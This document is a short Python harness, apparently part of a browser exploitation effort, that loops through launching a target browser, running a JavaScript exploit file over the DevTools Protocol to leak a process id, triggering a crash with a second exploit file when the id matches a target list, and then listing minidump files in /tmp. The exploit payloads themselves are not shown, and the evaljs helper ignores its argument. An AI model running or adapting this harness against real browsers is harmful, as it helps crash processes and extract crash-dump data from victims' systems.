import subprocess, re, time, json, sys
targets={1597,1599,1600,1609,1714,2212,2225,3056,3148,3969}
pidjs=open('/tmp/exploit_pidtid.js').read()
crashjs=open('/tmp/exploit_crash_udf.js').read()
def run(cmd, timeout=20):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def launch():
    run('timeout 20 python3 work/launch_peter.py >/dev/null 2>&1')
    time.sleep(2)
def evaljs(js):
    out=run('timeout 20 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"')
    m=re.search(r'ret=(\d+)', out)
    if not m: return None
    v=int(m.group(1)); return v>>16
def crash():
    run('timeout 20 node work/cdp_eval.mjs "$(cat /tmp/exploit_crash_udf.js)" >/dev/null 2>&1')
    time.sleep(2)
def list_tmp():
    out=run("timeout 20 node /tmp/cdp_nav_html.mjs 'file:///tmp/'")
    try:
        d=json.loads(out)
        return re.findall(r'addRow\("([^"]+)"', d['html'])
    except Exception:
        return []
for i in range(30):
    launch()
    pid=evaljs(pidjs)
    print('cycle',i,'pid',pid, flush=True)
    if pid in targets:
        print('HIT',pid, flush=True)
        crash()
        launch()
        names=list_tmp()
        print('minidumps:', [n for n in names if n.startswith('minidump-')], flush=True)
        break
    crash()
